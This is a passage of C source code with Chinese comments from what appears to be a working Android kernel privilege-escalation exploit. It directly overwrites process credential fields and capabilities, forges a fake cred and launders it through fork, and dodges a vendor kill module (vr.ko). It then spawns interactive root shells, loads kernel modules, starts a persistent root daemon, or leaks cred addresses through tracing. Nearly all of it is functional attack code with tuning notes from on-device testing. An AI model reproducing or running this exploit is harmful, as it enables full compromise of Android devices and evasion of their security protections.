 *   - /proc/kallsyms 里的地址是真是假 -> 决定 ksud 那条路到底通不通
 *   - /proc/kcore 能不能开
 *
 * 【为什么 CAP_SYSLOG 永远拿不到】
 *   cap[1] 只能靠写 cred+0x3c 得到，写入值是 node 的低 32 位。
 *   node = page + k*0x108 + 0x78，page 4K 对齐，两个常量都是 8 的倍数
 *   => node 恒为 8 字节对齐 => node 的低 3 位必为 0
 *   => cap[1] 的 bit0/1/2（CAP_MAC_OVERRIDE/MAC_ADMIN/SYSLOG）恒为 0。
 *   这不是概率问题，是地址对齐的必然结果。
 */
/*
 * ============ 前置声明（必须放在 capcheck_mode 之前）============
 *
 * 这两个 helper 定义在文件后半段，但 capcheck_mode() / do_insmod()
 * 先用到了。漏了会报：
 *   error: call to undeclared function 'read_proc_caps'
 *   error: static declaration of 'read_first_line' follows non-static declaration
 */
static int read_proc_caps(pid_t pid, unsigned long long *eff,
			  unsigned long long *prm, unsigned long long *bnd);
static int read_first_line(const char *path, char *out, size_t cap);

static int capcheck_mode(void)
{
	unsigned long long ce = 0, cp = 0, cb = 0;
	char b[160];
	int i;
	static const char *const syss[] = {
		"/proc/sys/kernel/kptr_restrict",
		"/proc/sys/kernel/perf_event_paranoid",
		"/proc/sys/kernel/modules_disabled",
	};

	logf("=== capcheck：只读盘点===\n");

	if (read_proc_caps(getpid(), &ce, &cp, &cb) == 0) {
		logf("[cap] CapEff=%#llx CapPrm=%#llx CapBnd=%#llx\n",
		     ce, cp, cb);
		logf("[cap]  bit16 SYS_MODULE   = %d\n",
		     !!(ce & (1ULL << 16)));
		logf("[cap]  bit21 SYS_ADMIN    = %d\n",
		     !!(ce & (1ULL << 21)));
		logf("[cap]  bit17 SYS_RAWIO    = %d\n",
		     !!(ce & (1ULL << 17)));
		logf("[cap]  bit1  DAC_OVERRIDE = %d\n",
		     !!(ce & (1ULL << 1)));
		logf("[cap]  bit34 SYSLOG       = %d\n",
		     !!(ce & (1ULL << 34)));
		if (!(ce >> 32))
			logf("[cap]  cap[1] 全 0 -> kallsyms 只能靠 kptr_restrict=0\n");
	} else {
		logf("[cap] 读不到自己的 Cap 行\n");
	}

	for (i = 0; i < (int) (sizeof syss / sizeof syss[0]); i++) {
		if (read_first_line(syss[i], b, sizeof b) >= 0)
			logf("[sys] %s = %s\n", syss[i], b);
		else
			logf("[sys] %s = <读不到>\n", syss[i]);
	}

	{
		int fd = open("/proc/kallsyms", O_RDONLY);

		if (fd < 0) {
			logf("[ksym] open 失败 errno=%d (%s)\n", errno,
			     strerror(errno));
		} else {
			ssize_t n = read(fd, b, sizeof b - 1);

			close(fd);
			if (n <= 0) {
				logf("[ksym] 读不到内容 errno=%d (%s)\n", errno,
				     strerror(errno));
			} else {
				int sp = 0, zero = 1, k;

				b[n] = 0;
				while (sp < n && b[sp] != ' ' && b[sp] != '\t')
					sp++;
				for (k = 0; k < sp; k++)
					if (b[k] != '0' && b[k] != 'x' &&
					    b[k] != 'X')
						zero = 0;
				logf("[ksym] 首行：%.48s\n", b);
				logf("[ksym] 地址%s -> ksud 需要的符号解析%s\n",
				     zero ? "全 0" : "可见",
				     zero ? "【不可用】" : "【可用】");
			}
		}
	}

	{
		struct stat st;

		if (stat("/proc/kcore", &st) == 0) {
			int fd = open("/proc/kcore", O_RDONLY);

			logf("[kcore] size=%lld open=%s\n",
			     (long long) st.st_size,
			     fd >= 0 ? "成功" : "失败");
			if (fd >= 0)
				close(fd);
		} else {
			logf("[kcore] 不存在\n");
		}
	}

	logf("=== capcheck 完===\n");
	return 0;
}

/*
 * 跑 --then 的命令：fork 子进程 exec，父进程 waitpid。
 *
 * 【为什么不在本进程直接 exec】
 *   如果 exec 被 vr.ko 杀掉（SIGKILL），直接 exec 的话整个 holder 就没了，
 *   日志上只能看到“什么都没发生”。走 fork 的话死的是孩子，父进程还活着，
 *   能立刻打出“被信号 9 杀掉”——这是唯一能把失败原因定住的观测点。
 *
 * 【fork 出来的孩子还有 caps 吗】有。
 *   copy_creds() 在非 CLONE_NEWUSER 情况下只是 atomic_inc(&cred->usage)，
 *   父子共享同一块 cred，所以 cap_effective 照样是 0xffffffXX。
 */
static int run_then(const char *cmd)
{
	pid_t p;
	int st = 0;

	if (!cmd || !*cmd)
		return 0;
	logf("[then] fork+exec: %s\n", cmd);
	fflush(NULL);
	p = fork();
	if (p < 0) {
		logf("[then] fork 失败 errno=%d (%s)\n", errno, strerror(errno));
		return -1;
	}
	if (p == 0) {
		execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
		_exit(127);
	}
	if (waitpid(p, &st, 0) < 0) {
		logf("[then] waitpid 失败 errno=%d\n", errno);
		return -1;
	}
	if (WIFEXITED(st)) {
		logf("[then] 退出码 %d\n", WEXITSTATUS(st));
		if (WEXITSTATUS(st) == 127)
			logf("[then] 127 = exec 失败\n");
		return WEXITSTATUS(st);
	}
	if (WIFSIGNALED(st)) {
		logf("[then] [!] 子进程被信号 %d 杀掉", WTERMSIG(st));
		if (WTERMSIG(st) == SIGKILL)
			logf("（SIGKILL 9：大概率是 vr.ko 在 commit_creds 里拦的；"
			     "不写 uid 本不该拦，请把这行发我）");
		logf("\n");
		return -WTERMSIG(st);
	}
	logf("[then] 未知状态 %#x\n", st);
	return -1;
}

/*
 * ============ 在进程内加载 .ko（不 exec，保留 cap_effective）============
 *
 * 【为什么必须不 exec】
 *   execve -> cap_bprm_creds_from_file()：
 *       new->cap_permitted = cap_combine(old->cap_permitted, old->cap_bset);
 *       new->cap_effective = cap_intersect(new->cap_permitted, new->cap_bset);
 *   我们只写了 cap_effective，cap_bset 仍是 0（而且本机 CapBnd=0x8000c0
 *   也没有 bit16），所以 exec 之后 CapEff 必然归 0。
 *   已上机验证：Uid 0 0 0 0 且 CapEff 0000000000000000。
 *
 * 【为什么也不碰 uid】
 *   may_init_module() 只查 capable(CAP_SYS_MODULE) 和 modules_disabled，
 *   不看 uid。所以只打 capeff 一发就够，少打两发 = 少两个 40% 的失败率。
 *
 * 【为什么要 mmap 而不是直接用栈/堆】
 *   .ko 可能几 MB，init_module 要完整读进连续内存；malloc 大块会走 mmap，
 *   这里直接 mmap 更确定。
 */
static int do_insmod(const char *path)
{
	struct stat st;
	unsigned char *buf;
	long len, got;
	int fd, rc, e;

	if (!path || !*path) {
		logf("[!] 没给 .ko 路径\n");
		return -1;
	}
	if (stat(path, &st) != 0) {
		logf("[!] stat(%s) 失败 errno=%d (%s)\n", path, errno,
		     strerror(errno));
		return -1;
	}
	len = (long) st.st_size;
	if (len <= 0 || len > (64L << 20)) {
		logf("[!] %s 大小可疑：%ld 字节\n", path, len);
		return -1;
	}
	buf = mmap(NULL, (size_t) len, PROT_READ | PROT_WRITE,
		   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	if (buf == MAP_FAILED) {
		logf("[!] mmap(%ld) 失败 errno=%d\n", len, errno);
		return -1;
	}
	fd = open(path, O_RDONLY);
	if (fd < 0) {
		logf("[!] open(%s) 失败 errno=%d (%s)\n", path, errno,
		     strerror(errno));
		return -1;
	}
	got = (long) read(fd, buf, (size_t) len);
	close(fd);
	if (got != len) {
		logf("[!] 读不全：%ld / %ld errno=%d\n", got, len, errno);
		return -1;
	}
	logf("[insmod] uid=%d euid=%d  %s  %ld 字节 -> init_module\n",
	     getuid(), geteuid(), path, len);
	errno = 0;
#ifndef SYS_init_module
#define SYS_init_module 105
#endif
	rc = (int) syscall(SYS_init_module, buf, (unsigned long) len, "");
	e = errno;

	if (rc == 0)
		logf("[insmod] init_module 返回 0：模块已进内核\n");
	else
		logf("[insmod] init_module 返回 %d errno=%d (%s)\n",
		     rc, e, strerror(e));

	/*
	 * EEXIST / EBUSY：模块本来就在里面（重跑、或 KSU 已经自加载过）。
	 * 这不是失败 —— ksud late-load 照样该跑。
	 */
	if (rc == 0 || e == EEXIST || e == EBUSY) {
		if (rc != 0)
			logf("[insmod] 已在 / 正被占用，继续走 late-load\n");
		logf("[insmod] [OK] 下一步：fork+exec 命令\n");
		return run_then(g_then_cmd);
	}
	if (e == EPERM) {
		logf("[insmod] EPERM 三种可能：\n");
		logf("[insmod]   ① modules_disabled=1\n"
		     "          cat /proc/sys/kernel/modules_disabled\n");
		logf("[insmod]   ② SELinux 拦了 kernel module_load -> 加 --with-sel 重跑\n");
		logf("[insmod]   ③ capeff 那一发没落\n");
	} else if (e == ENOEXEC || e == EINVAL) {
		logf("[insmod] 模块格式/签名/版本不匹配，不是权限问题\n");
		logf("[insmod]   用 uname -r 比一下 .ko 的 vermagic\n");
	}
	return rc;
}

/* 把自己换成 root shell（不返回）。stdin 不是 tty 时不要 -i */
static void exec_root_shell(void)
{
	char *const av_i[] = { (char *) "sh", (char *) "-i", NULL };
	char *const av_p[] = { (char *) "sh", NULL };
	char *envp[] = {
		(char *) "PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
		(char *) "HOME=/",
		(char *) "USER=root",
		(char *) "LOGNAME=root",
		(char *) "ANDROID_DATA=/data",
		(char *) "ANDROID_ROOT=/system",
		(char *) "PS1=# ",
		(char *) "TERM=xterm",
		NULL
	};

	execve("/system/bin/sh", isatty(0) ? av_i : av_p, envp);
	logf("[root] execve(/system/bin/sh) 失败 errno=%d\n", errno);
}

/*
 * 子进程：exec 成自己，拿一份【私有的真 cred】，然后阻塞在 fd 3 上。
 *   fd 3 = 父 -> 子（'R' 询问当前 uid，'G' 开工）
 *   fd 4 = 子 -> 父（struct child_report）
 * 为什么要 exec：exec 会走一次 prepare_creds()，在 cred_jar 里分配一个新对象，
 * 而且 exec 之后 task->cred == task->real_cred，后面 fake cred 装上再 fork
 * 才不会被 commit_creds 的 BUG_ON(task->cred != old) 打死。
 */
static const char *g_leak_mode = "fake";

static int wait_child_main(const char *mode)
{
	struct child_report rep;
	char ch;
	int hello = CHILD_HELLO;

	pin(g_cpu);
	/*	记下进本函数时的 uid（= 植入前的原始值），用来区分 cred 有没有被换 */
	int orig_uid = (int) syscall(SYS_getuid);

	if (write(4, &hello, sizeof(hello)) != sizeof(hello))
		_exit(130);
	if (read(3, &ch, 1) != 1)
		_exit(131);

	for (;;) {
		if (ch == 'G' || ch == 'Q')
			break;
		if (ch == 'R') {
			memset(&rep, 0, sizeof(rep));
			rep.magic = CHILD_MAGIC;
			rep.uid = (int) syscall(SYS_getuid);
			rep.euid = (int) syscall(SYS_geteuid);
			if (write(4, &rep, sizeof(rep)) != (ssize_t) sizeof(rep))
				/*
				 * 132 不再用：把“cred 到底变没变”编进 exit code，
				 * 因为写管道被拒时我们拿不到报告，只能靠这个传出来。
				 *   200 = getuid() 已经变了 -> cred 真被换了
				 *   201 = 还是原来的 -> cred 未变
				 */
				_exit(rep.uid == orig_uid ? 201 : 200);
		}
		/*
		 * 'P' = 主动 renew 一次 cred，目的就一个：造出一次【唯一】的
		 * cred_jar 分配，让父进程从 trace 里无歧义地拿到自己的 cred 地址。
		 *
		 * 为何需要这个：execve 一条路径上会看到 2 个同尺寸、同调用点
		 * （low21 都是 0x1aee8c）的 cred 分配，无法从 trace 上区分哪个是
		 * 活的（实测就是 “歧义：2 个候选” 一直拒写）。而这里只跑一次
		 * setresuid，窗口里除了它没别的 cred 分配。
		 *
		 * 为何用 setresuid(u,u,u) 而不是别的：
		 *   - 设成【自己当前的 uid】是永远合法的（纯 DAC，不需要 CAP_SETUID）；
		 *   - 【但本机上这个调用什么也不做，所以它不能当探针】
		 *     PD2304 实测：sites 那次连跑 8 次 setresuid(u,u,u)，
		 *     cred 分配记录是 0 条（整段 trace 里只有 fork 的 copy_creds 那 1 条）。
		 *     说明 __sys_setresuid 在三个新值都不变时直接 return 0，
		 *     既不 prepare_creds 也不 commit_creds —— 也就走不到 vr 的钩子。
		 *     曾经拿 ``子进程没死 = vr 已清'' 当判据，就是这么错的。
		 *   - 需要“造一次真实 cred 分配”时用 fork（copy_creds 必进
		 *     prepare_creds），这也正是 credleak 现在的做法。
		 */
		if (ch == 'P') {
			long r;
			int e;

			errno = 0;
			r = syscall(SYS_setresuid, getuid(), getuid(), getuid());
			e = errno;
			memset(&rep, 0, sizeof(rep));
			rep.magic = CHILD_MAGIC;
			rep.setuid_ret = (int) r;
			rep.setuid_errno = e;
			rep.uid = (int) syscall(SYS_getuid);
			rep.euid = (int) syscall(SYS_geteuid);
			if (write(4, &rep, sizeof(rep)) != (ssize_t) sizeof(rep))
				_exit(133);
		}
		if (read(3, &ch, 1) != 1)
			_exit(131);
	}
	close(3);

	memset(&rep, 0, sizeof(rep));
	rep.magic = CHILD_MAGIC;
	rep.uid = (int) syscall(SYS_getuid);
	rep.euid = (int) syscall(SYS_geteuid);
	logf("[child] woke uid=%d euid=%d\n", rep.uid, rep.euid);

	if (!strcmp(mode, "fake")) {
		int st = 0;
		pid_t w;

		(void) write(4, &rep, sizeof(rep));
		close(4);
		logf("[fake] child uid=%d euid=%d; forking worker\n", rep.uid,
		     rep.euid);
		w = fork();
		if (w == 0) {
			char *const av_ksu[] = {
				(char *) "sh",
				(char *) "/data/local/tmp/ksu_stage.sh",
				NULL };
			char *const av_sh[] = { (char *) "sh", NULL };
			char *const av_true[] = { (char *) "true", NULL };
			char *envp[] = {(char *) "PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
					(char *) "HOME=/",
					(char *) "TMPDIR=/data/local/tmp",
					(char *) "ANDROID_DATA=/data",
					(char *) "ANDROID_ROOT=/system",
					NULL};
			long rg, ru;
			int e1;

			/*
			 * SIG_IGN 会跨 exec 继承（POSIX：被忽略的信号仍然是忽略）。
			 * 父进程为了保命把 INT/QUIT/HUP/TERM 全设成了 SIG_IGN，
			 * 这里必须恢复成 SIG_DFL，shell 才对 Ctrl-C / SIGHUP 有反应。
			 */
			signal(SIGHUP, SIG_DFL);
			signal(SIGINT, SIG_DFL);
			signal(SIGQUIT, SIG_DFL);
			signal(SIGTERM, SIG_DFL);
			errno = 0;
			rg = syscall(SYS_setresgid, 0, 0, 0);
			e1 = errno;
			errno = 0;
			ru = syscall(SYS_setresuid, 0, 0, 0);
			logf("[fake] worker setresgid=%ld/%d setresuid=%ld/%d "
			     "uid=%d euid=%d\n", rg, e1, ru, errno,
			     (int) syscall(SYS_getuid), (int) syscall(SYS_geteuid));
			/*
			 * 【能力功能自检：唯一能证明 cap 真的生效的判据】
			 *
			 * /proc/self/status 里的 CapEff 只是【数字】，cap_capable()
			 * 先比 cred->user_ns 是不是 &init_user_ns 本身（指针相等），
			 * 再比数字。曾出现过：数字满、user_ns 写成直接映射别名
			 * ⇒ 每次 capable() 都 -EPERM ⇒ uid=0 但什么都干不了。
			 *
			 * 这里做 ls 同款调用：open(/data/local/tmp, O_DIRECTORY)。
			 * 它是 0771 shell:shell，others 只有 x，读目录必须靠
			 * CAP_DAC_READ_SEARCH。所以：
			 *   fd >= 0  -> cap 真的生效（接着进 shell）
			 *   EACCES   -> cap 还是废的（user_ns 地址不对/未生效）
			 *   EPERM    -> 同上
			 * 这一行比 [ksu] 那些回显有价值得多。
			 */
			{
				int fd = (int) syscall(SYS_openat, AT_FDCWD,
						       "/data/local/tmp",
						       O_RDONLY | O_DIRECTORY, 0);
				int ee = errno;

				logf("[cap] 自检 open(/data/local/tmp, O_DIRECTORY) = %d "
				     "errno=%d(%s)  —— 需要 CAP_DAC_READ_SEARCH\n",
				     fd, fd < 0 ? ee : 0,
				     fd < 0 ? strerror(ee) : "ok");
				if (fd >= 0)
					close(fd);
			}
			/*
			 * 【2026-12-01 修正：这里原来无条件跑 ksu_stage.sh】
			 *
			 * 后果就是 post=shell 也永远拿不到 shell：日志里
			 *   [ksu] uid=0 selinux=Permissive
			 *   [ksu] ksud=/data/local/tmp/ksud ... KSU_MISSING
			 * 打完就直接 exit，用户被吐回 adb 提示符。
			 *
			 * 而参考实现里 post 是【真的 post】，ksu 只是 insmod/ksud
			 * 那条支线（g_post == P_THEN）的事。现在按 g_post 分派。
			 */
			switch (g_post) {
			case P_ROOTD:
				/*
				 * 【miro 对标点】docs/04-technical.md §9 ⑤：
				 * daemon 自己不 exec —— exec 走 install_exec_creds ->
				 * commit_creds，那是 vr 唯一的检查点。
				 * worker 现在已经是一份【真 cred_jar 对象】
				 * （fork 时 copy_creds 复制，setresuid 时 prepare_creds 再分配），
				 * real_cred == cred、uid=0、FULLCAP、security 是合法 LSM blob，
				 * 所以它【退出是安全的】，可以被 clean 收掉。
				 * 只有客户端要的 sh 才 exec。
				 */
				logf("[fake] post=rootd：worker 转常驻守护\n");
				rootd_run();
				break;
			case P_THEN:
				logf("[fake] post=then：跑 /data/local/tmp/ksu_stage.sh\n");
				execve("/system/bin/sh", av_ksu, envp);
				break;
			case P_EXIT:
				_exit(0);
				break;
			case P_TRUE:
				execve("/system/bin/true", av_true, envp);
				break;
			case P_LOWER:
				(void) syscall(SYS_setresuid, 2000, 2000, 2000);
				logf("[fake] post=lower uid=%d\n",
				     (int) syscall(SYS_getuid));
				_exit(0);
				break;
			case P_SH:
				execve("/system/bin/sh", av_sh, envp);
				break;
			default:
				/*
				 * P_SHELL（默认）及其他：交互式 root shell。
				 * exec_root_shell 按 isatty(0) 决定加不加 -i，
				 * 所以 `adb shell ... fakeshell` 直接就是可用 shell。
				 * 注意：本行之后不返回；shell 退出时 holder 才收尾。
				 */
				logf("[fake] post=shell：execve(/system/bin/sh -i)，"
				     "下面就是 root shell\n");
				exec_root_shell();
				break;
			}
			logf("[fake] worker exec 失败 errno=%d (%s)\n", errno,
			     strerror(errno));
			_exit(127);
		}
		if (g_post == P_ROOTD) {
			/*
			 * worker 已经是 rootd，永不退出，waitpid 会永久阻塞。
			 * 这就是 miro §2/§9 的“holder 交页后自退”：
			 * holder 一退，它的 fd 副本关掉，但 daemon 还握着同一批
			 * socket -> 页不会回 buddy；exit_creds 读到的也是活页。
			 */
			logf("[fake] holder 交页：不 wait，自退\n");
			usleep(300000);
			_exit(0);
		}
		if (w > 0)
			waitpid(w, &st, 0);
		logf("[fake] worker exit=%#x\n", st);
		_exit(0);
	}

	if (!strcmp(mode, "root")) {
		long rg = 0, ru = 0;
		int eg = 0, eu = 0;
		int i;

		/*
		 * ===== root holder：先报告，再等指令，再活 5 秒 =====
		 *
		 * 【现在父进程发的是 'Q'】
		 *   cred 的 uid/euid/fsuid 已经由漏洞原语【直写】成 0 了，
		 *   根本不需要这个进程再去 setresuid —— 而实测两次都是：
		 *   uid=0 时进程活得好好的，一调 setresuid(0,0,0) 就消失。
		 *   所以默认路径拿到 'Q' 就直接跳到 5 秒观察窗。
		 *
		 * 【'G' 分支保留但不使用】
		 *   仅当有人想验证“vr.ko 到底能不能被清掉”时才用 --with-vr 走老路。
		 *
		 * 【先报告再动的理由】
		 *   父进程要先在 /proc 里看到 Uid[0]==0，才能把“写落地”和
		 *   “后续被杀”这两件事分开——不然失败时永远不知道断在哪一步。
		 */
		memset(&rep, 0, sizeof(rep));
		rep.magic = CHILD_MAGIC;
		rep.stage = 1;
		rep.uid = (int) syscall(SYS_getuid);
		rep.euid = (int) syscall(SYS_geteuid);
		rep.ruid = rep.uid;
		rep.reuid = rep.euid;
		if (write(4, &rep, sizeof(rep)) != (ssize_t) sizeof(rep))
			_exit(134);
		logf("[root] holder#1uid=%d euid=%d\n",
		     rep.uid, rep.euid);

		if (ch == 'G') {
			errno = 0;
			rg = syscall(SYS_setresgid, 0, 0, 0);
			eg = errno;
			errno = 0;
			ru = syscall(SYS_setresuid, 0, 0, 0);
			eu = errno;
		} else {
			rg = -2;	/* -2 = 父进程要求跳过提权（现在是默认路径） */
			ru = -2;
		}
		memset(&rep, 0, sizeof(rep));
		rep.magic = CHILD_MAGIC;
		rep.stage = 2;
		rep.setgid_ret = (int) rg;
		rep.setgid_errno = eg;
		rep.setuid_ret = (int) ru;
		rep.setuid_errno = eu;
		rep.uid = (int) syscall(SYS_getuid);
		rep.euid = (int) syscall(SYS_geteuid);
		rep.ruid = rep.uid;
		rep.reuid = rep.euid;
		(void) write(4, &rep, sizeof(rep));
		logf("[root] holder#2 setresgid=%ld/%d setresuid=%ld/%d uid=%d euid=%d\n",
		     rg, eg, ru, eu, rep.uid, rep.euid);

		/*
		 * 5 秒存活观察窗。父进程在这段时间里每 250ms 读一次
		 * /proc/<pid>/status：
		 *   读不到      -> 进程没了（vr.ko 直接 SIGKILL；实测 WTERMSIG=9）
		 *   State == T  -> 被冻住了（旧假设，实测从未出现过）
		 *   一直 S/R    -> 真的活着
		 *
		 * 分成 50 个 100ms 而不是一个 usleep(5s)：SIGKILL 能立刻打断，
		 * 父进程才能把“被杀”和“自己退出”区分开。
		 */
		for (i = 0; i < 50; i++)
			usleep(100000);

		memset(&rep, 0, sizeof(rep));
		rep.magic = CHILD_MAGIC;
		rep.stage = 3;
		rep.uid = (int) syscall(SYS_getuid);
		rep.euid = (int) syscall(SYS_geteuid);
		(void) write(4, &rep, sizeof(rep));
		close(4);
		logf("[root] holder#3 活过 5 秒：uid=%d euid=%d\n", rep.uid, rep.euid);

		/* 5 秒之后的分叉，判据见 g_post 那段注释 */
		switch (g_post) {
		case P_EXIT:
			logf("[root] post=exit：不转换，直接退出\n");
			_exit(0);
		case P_TRUE: {
			char *const av[] = { (char *) "true", NULL };
			char *const ev[] = { (char *) "PATH=/system/bin", NULL };

			logf("[root] post=true：execve(/system/bin/true)\n");
			execve("/system/bin/true", av, ev);
			logf("[root] post=true：execve 返回 errno=%d\n",
			     errno);
			_exit(0);
		}
		case P_LOWER: {
			long rr;
			int ee;

			errno = 0;
			rr = syscall(SYS_setresuid, 2000, 2000, 2000);
			ee = errno;
			logf("[root] post=lower：setresuid(2000,2000,2000)=%ld/%d"
			     " uid=%d\n", rr, ee,
			     (int) syscall(SYS_getuid));
			_exit(0);
		}
		case P_SHELL: {
			logf("\n[root] 进入 root shell。想确认就敲：\n");
			logf("        id; grep -E '^(Uid|Cap)' /proc/self/status\n");
			logf("[root] 退出 shell 后本进程收尾，adb 就会返回。\n\n");
			exec_root_shell();
			_exit(0);
		}
		case P_INSMOD: {
			/*
			 * 【不 exec】。理由见 do_insmod() 上方：
			 * exec 会把 cap_effective 重算成 permitted ∩ bset，
			 * 而 bset 是 0 => CapEff 归 0 => CAP_SYS_MODULE 就没了。
			 */
			logf("\n[insmod] uid=%d euid=%d CapEff 应含 bit16，"
			     "本进程直接加载模块\n", getuid(), geteuid());
			do_insmod(g_ko_path);
			_exit(0);
		}
		case P_THEN: {
			/*
			 * 【不加载 .ko，直接跑命令】
			 *
			 * 这是 ksud 路线的正确形态：
			 *   ksud late-load 自己会去管理器 App 的 lib/arm64/ 里
			 *   找 libksud.so 并加载匹配的 .ko，不需要我们先把 .ko
			 *   搬到 /data/local/tmp。
			 *
			 * 我们只负责把 CAP_SYS_MODULE 塞进 cred。至于 capeff
			 * 是 cred+0x34 那一发，没碰 uid 也没碰 cred->user，
			 * 所以下面 fork+exec 不会吃 vr。
			 */
			logf("\n[then] uid=%d euid=%d 不加载 .ko，直接跑命令\n",
			     getuid(), geteuid());
			run_then(g_then_cmd);
			_exit(0);
		}
		case P_FORKEXEC: {
			/*
			 * 【Step A：先用 fork 把伪造 cred 洗成真 cred，再 exec】
			 *
			 * 为什么不能直接 exec：
			 *   execve -> install_exec_creds -> commit_creds，而 commit_creds
			 *   第一句就是
			 *       BUG_ON(task->cred != old);   // old = task->real_cred
			 *   伪造 cred 时只有 task->cred 被换，real_cred 还是原来的
			 *   => 必然不等 => BUG() => 整机 panic。与概率无关。
			 *
			 * fork 走的是 copy_creds，不是 commit_creds：
			 *   new = prepare_creds();           // cred_jar 新对象 + memcpy(current->cred)
			 *   p->cred = p->real_cred = get_cred(new);
			 * 于是子进程拿到一份【真的 cred 对象】，内容是我们伪造那份，
			 * 且 real_cred == cred，后续 exec / setresuid 都不会碰 BUG_ON。
			 *
			 * 还有两个附带好处（prepare_creds 帮我们做了）：
			 *   usage 被内核重置；security 由 selinux_cred_prepare 重新 kmemdup；
			 *   user / user_ns / ucounts / group_info 走 get_* 引用计数。
			 *
			 * 【仍然存在的依赖】子 cred 的 user 指针还是伪造值。
			 * 若指向页内假 user_struct，这一页必须活到 shell 结束 ——
			 * 本进程会一直握着 socket 并在这里 wait，不要提前退出。
			 */
			pid_t c;
			int cst = 0;

			logf("[root] post=forkexec：fork 出一份真 cred，再让子进程 exec\n");
			c = fork();
			if (c < 0) {
				logf("[!] fork 失败 errno=%d\n", errno);
				_exit(4);
			}
			if (c == 0) {
				char *const av[] = { (char *) "sh", (char *) "-i", NULL };
				char *const ev[] = {
					(char *) "PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
					(char *) "HOME=/",
					(char *) "ANDROID_DATA=/data",
					(char *) "ANDROID_ROOT=/system",
					NULL
				};

				logf("\n[child] 真 cred 已就位，execve(/system/bin/sh -i)\n");
				logf("[child] 判据：id; grep -E '^(Uid|Cap)' /proc/self/status\n\n");
				execve("/system/bin/sh", av, ev);
				logf("[child] execve 返回 errno=%d\n", errno);
				_exit(127);
			}
			logf("[root] fork -> child=%d；父进程只 wait，不 exec\n", (int) c);
			while (waitpid(c, &cst, 0) < 0 && errno == EINTR)
				;
			if (WIFSIGNALED(cst))
				logf("[root] 子 shell 被信号 %d 杀掉\n", WTERMSIG(cst));
			else
				logf("[root] 子 shell 退出 status=%#x\n", cst);
			_exit(0);
		}
		case P_SETID: {
			/*
			 * 【省步数专用】只打 uid 一发，剩下三个用一次 setresuid 拿下来。
			 *
			 * 为什么内核会允许：__sys_setresuid 对每个新 id 的许可条件是
			 * "新值等于 old->uid/euid/suid/fsuid 之一"。此刻 cred->uid 已经
			 * 是 0（--creds uid 打过了）⇒ 0 == old->uid 恒成立 ⇒ 三个都允许。
			 * 末尾有 new->fsuid = new->euid，所以四个 id 一次全 0。
			 *
			 * 【代价：会产生一次 commit_creds，也就是 vr 的检查点】
			 * 如果 cred->user->uid 还是 2000（没打 user 那发），
			 * 判据 ② 必炸（v2=0 而 v4->uid=2000）。所以这个分支
			 * 只有在下面两种情况之一下才安全：
			 *   a) 先用 pd2304plant fake 换上整个假 cred（user=真 root_user）
			 *   b) vr 已经被打哑（off_1A568 = 0）
			 * 否则请用 --creds uid,euid,fsuid 老老实实打三发。
			 */
			long rr;
			int ee;
			int uu[4] = { -1, -1, -1, -1 };

			errno = 0;
			rr = syscall(SYS_setresuid, 0, 0, 0);
			ee = errno;
			read_my_ids(uu, NULL);
			logf("[root] post=setid：setresuid(0,0,0)=%ld errno=%d ->"
			     " Uid: %d %d %d %d\n",
			     rr, ee, uu[0], uu[1], uu[2], uu[3]);
			if (rr) {
				logf("[!] setresuid 失败：cred->uid 还不是 0？\n");
				_exit(3);
			}
			exec_root_shell();
			_exit(0);
		}
		case P_ROOTD:
			/*
			 * 【不 exec】。exec 会走 install_exec_creds -> commit_creds，
			 * 那是 vr 唯一的触发点；daemon 就停在这份 fork 出来的 cred 上，
			 * 一次 cred 事件都不产生。只有客户端要的 sh 才 exec。
			 */
			logf("[root] post=rootd：转常驻守护\n");
			rootd_run();
			_exit(0);
		default: {
			char *const av[] = {
				(char *) "sh", (char *) "-c",
				(char *) "id; grep -E '^(Uid|Gid|Cap)' /proc/self/status",
				NULL
			};
			char *envp[] = {
				(char *) "PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
				(char *) "HOME=/",
				(char *) "ANDROID_DATA=/data",
				(char *) "ANDROID_ROOT=/system",
				NULL
			};

			logf("[root] post=sh：execve(/system/bin/sh)\n");
			execve("/system/bin/sh", av, envp);
			logf("[root] post=sh：execve 返回 errno=%d\n", errno);
			break;
		}
		}
		_exit(127);
	}

	{
		long sg = syscall(SYS_setresgid, 0, 0, 0);
		long su = syscall(SYS_setresuid, 0, 0, 0);

		rep.setuid_ret = (int) su;
		rep.setuid_errno = errno;
		rep.ruid = (int) syscall(SYS_getuid);
		rep.reuid = (int) syscall(SYS_geteuid);
		(void) sg;
		(void) write(4, &rep, sizeof(rep));
		close(4);
		logf("[child] setuid(0)=%d ruid=%d euid=%d\n", rep.setuid_ret,
		     rep.ruid, rep.reuid);
	}
	_exit(0);
}

/*
 * 读一条 struct child_report，带超时。返回 0 = 成功。
 *
 * 用 poll 而不是裸 read：子进程要是死在 setresuid 里（例如 vr.ko 把它干掉），
 * 裸 read 会挂到 4 秒的 waitpid 循环才结束，而且那样只能报“没回报”，
 * 分不清是“没报”还是“报了不是这个结构”。
 */
static int read_st_report(int fd, struct child_report *rep, int ms)
{
	struct pollfd pf = {.fd = fd, .events = POLLIN};
	ssize_t r;

	if (poll(&pf, 1, ms) <= 0)
		return -1;
	r = read(fd, rep, sizeof(*rep));
	if (r != (ssize_t) sizeof(*rep))
		return -1;
	return rep->magic == CHILD_MAGIC ? 0 : -1;
}

/* 带超时地读一个 int（hello 握手用）。0 = 成功。 */
static int read_int_timeout(int fd, int *out, int ms)
{
	struct pollfd pf = {.fd = fd, .events = POLLIN};

	if (poll(&pf, 1, ms) <= 0)
		return -1;
	return read(fd, out, sizeof(*out)) == (ssize_t) sizeof(*out) ? 0 : -1;
}

static unsigned long long leak_cred(unsigned char *raw, pid_t *out_pid,
				    int *out_go, int *out_st,
				    unsigned long long *task_out)
{
	for (int attempt = 0; attempt < 4; attempt++) {
		int go[2], st[2];
		pid_t p;
		long n, nb;
		unsigned long long R = 0, site = 0, task = 0;
		unsigned long long RB = 0, siteB = 0;
		int c = 0, tc = 0, hello = 0, cb = 0;
		struct child_report rp;

		if (pipe(go) || pipe(st))
			return 0;
		/*
		 * 必须在 fork 之前开 trace：copy_process() 的 task_struct
		 * 分配是在【父上下文】里做的，晚了就抓不到。
		 */
		trace_start();
		p = fork();
		if (p == 0) {
			/*
			 * 把子进程钉到 g_cpu。
			 *
